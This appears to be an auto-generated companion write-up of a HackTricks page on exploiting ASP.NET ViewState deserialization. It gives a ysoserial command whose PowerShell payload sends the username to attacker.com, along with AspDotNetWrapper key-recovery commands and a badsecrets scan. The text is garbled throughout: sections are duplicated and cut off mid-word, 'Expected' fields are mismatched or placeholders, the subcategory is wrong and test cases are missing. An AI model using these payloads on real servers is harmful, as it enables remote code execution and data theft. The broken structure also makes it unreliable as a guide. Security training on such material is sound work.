# Exploiting \ \ VIEWSTATE without knowing the secrets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-964999D628D02167`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/deserialization/exploiting-__viewstate-parameter.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/exploiting-__viewstate-parameter.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

ViewState serves as the default mechanism in ASP.NET to maintain page and control data across web pages. During the rendering of a page's HTML, the current state of the page and values to be preserved during a postback are serialized into base64-encoded strings. These strings are then placed in hidden ViewState fields. ViewState information can be characterized by the following properties or their combinations: Base64: This format is utilized when both EnableViewStateMac and ViewStateEncryptionMode attributes are set to false. Base64 + MAC (Message Authentication Code) Enabled: Activation of MAC is achieved by setting the EnableViewStateMac attribute to true. This provides integrity verifica

## Concept

ViewState serves as the default mechanism in ASP.NET to maintain page and control data across web pages. During the rendering of a page's HTML, the current state of the page and values to be preserved during a postback are serialized into base64-encoded strings. These strings are then placed in hidden ViewState fields. ViewState information can be characterized by the following properties or their combinations: Base64: This format is utilized when both EnableViewStateMac and ViewStateEncryptionMode attributes are set to false. Base64 + MAC (Message Authentication Code) Enabled: Activation of MAC is achieved by setting the EnableViewStateMac attribute to true. This provides integrity verifica

## Objective

Reproduce the documented solution for Exploiting \ \ VIEWSTATE without knowing the secrets and recover the flag.

## Prerequisites

- Install: pip install badsecrets

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Test Case: 1 – EnableViewStateMac=false and viewStateEncryptionMode=false
- Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false
- Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false (command 2)
- Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false (command 3)

## Tools

burpsuite, python, strings, file, git

## Phases

### analysis: Test Case: 1 – EnableViewStateMac=false and viewStateEncryptionMode=false

It is also possible to disable the ViewStateMAC completely by setting the AspNetEnforceViewStateMac registry key to zero in: Identifying ViewState Attributes You can try to identify if ViewState is MAC protected by capturing a request containing this parameter with BurpSuite. If Mac is not used to protect the parameter you can exploit it using YSoSerial.Net

Documented artifact:
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\.NETFramework\v{VersionHere}

**Expected:** ysoserial.exe -o base64 -g TypeConfuseDelegate -f ObjectStateFormatter -c "powershell.exe Invoke-WebRequest -Uri http://attacker.com/$env:UserName"

### analysis: Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false

In order to enable ViewState MAC for a specific page we need to make following changes on a specific aspx file: We can also do it for overall application by setting it on the web.config file as shown below: As the parameter is MAC protected this time to successfully execute the attack we first need the key used. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key used. Badsecrets is another tool which can identify known machineKeys. It is written in Python, so unlike Blacklist3r

**Expected:** bbot -f subdomain-enum -m badsecrets -t evil.corp

### analysis: Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false (command 2)

In order to enable ViewState MAC for a specific page we need to make following changes on a specific aspx file: We can also do it for overall application by setting it on the web.config file as shown below: As the parameter is MAC protected this time to successfully execute the attack we first need the key used. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key used. Badsecrets is another tool which can identify known machineKeys. It is written in Python, so unlike Blacklist3r

Documented artifact:

**Expected:** bbot -f subdomain-enum -m badsecrets -t evil.corp

### analysis: Test Case: 2 – .Net < 4.5 and EnableViewStateMac=true & ViewStateEncryptionMode=false (command 3)

In order to enable ViewState MAC for a specific page we need to make following changes on a specific aspx file: We can also do it for overall application by setting it on the web.config file as shown below: As the parameter is MAC protected this time to successfully execute the attack we first need the key used. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key used. Badsecrets is another tool which can identify known machineKeys. It is written in Python, so unlike Blacklist3r

Documented artifact:
AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata /wEPDwUKLTkyMTY0MDUxMg9kFgICAw8WAh4HZW5jdHlwZQUTbXVsdGlwYXJ0L2Zvcm0tZGF0YWRkbdrqZ4p5EfFa9GPqKfSQRGANwLs= --decrypt --purpose=viewstate --modifier=6811C9FF --macdecode --TargetPagePath "/Savings-and-Investments/Application/ContactDetails.aspx" -f out.txt --IISDirPath="/"

--encrypteddata : __VIEWSTATE parameter value of the target application
--modifier : __VIWESTATEGENERATOR parameter value

**Expected:** bbot -f subdomain-enum -m badsecrets -t evil.corp

### analysis: Test Case: 4 – .Net >= 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true/false except both attribute to false

We can force the usage of ASP.NET framework by specifying the below parameter inside the web.config file as shown below. Alternatively, this can be done by specifying the below option inside the machineKey paramter of web.config file. As in the previous the value is encrypted. Then, to send a valid payload the attacker need the key. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key being used: For a more detailed description for IISDirPath and TargetPagePath refer here Or, wit

Documented artifact:

**Expected:** shown below.

### analysis: Test Case: 4 – .Net >= 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true/false except both attribute to false (command 2)

We can force the usage of ASP.NET framework by specifying the below parameter inside the web.config file as shown below. Alternatively, this can be done by specifying the below option inside the machineKey paramter of web.config file. As in the previous the value is encrypted. Then, to send a valid payload the attacker need the key. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key being used: For a more detailed description for IISDirPath and TargetPagePath refer here Or, wit

```bash
compatibilityMode="Framework45"
```

**Expected:** shown below.

### analysis: Test Case: 4 – .Net >= 4.5 and EnableViewStateMac=true/false and ViewStateEncryptionMode=true/false except both attribute to false (command 3)

We can force the usage of ASP.NET framework by specifying the below parameter inside the web.config file as shown below. Alternatively, this can be done by specifying the below option inside the machineKey paramter of web.config file. As in the previous the value is encrypted. Then, to send a valid payload the attacker need the key. You can try to use Blacklist3r(AspDotNetWrapper.exe) to find the key being used: For a more detailed description for IISDirPath and TargetPagePath refer here Or, wit

Documented artifact:
AspDotNetWrapper.exe --keypath MachineKeys.txt --encrypteddata bcZW2sn9CbYxU47LwhBs1fyLvTQu6BktfcwTicOfagaKXho90yGLlA0HrdGOH6x/SUsjRGY0CCpvgM2uR3ba1s6humGhHFyr/gz+EP0fbrlBEAFOrq5S8vMknE/ZQ/8NNyWLwg== --decrypt --purpose=viewstate  --valalgo=sha1 --decalgo=aes --IISDirPath "/" --TargetPagePath "/Content/default.aspx"

--encrypteddata = {__VIEWSTATE parameter value}
--IISDirPath = {Directory path of website in IIS}
--TargetPagePath = {Target page path in application}

**Expected:** shown below.

### analysis: Test Case 6 – ViewStateUserKeys is being used

The ViewStateUserKey property can be used to defend against a CSRF attack. If such a key has been defined in the application and we try to generate the ViewState payload with the methods discussed till now, the payload won’t be processed by the application.\ You need to use one more parameter in order to create correctly the payload:

```bash
--viewstateuserkey="randomstringdefinedintheserver"
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/deserialization/exploiting-__viewstate-parameter.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/deserialization/exploiting-__viewstate-parameter.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
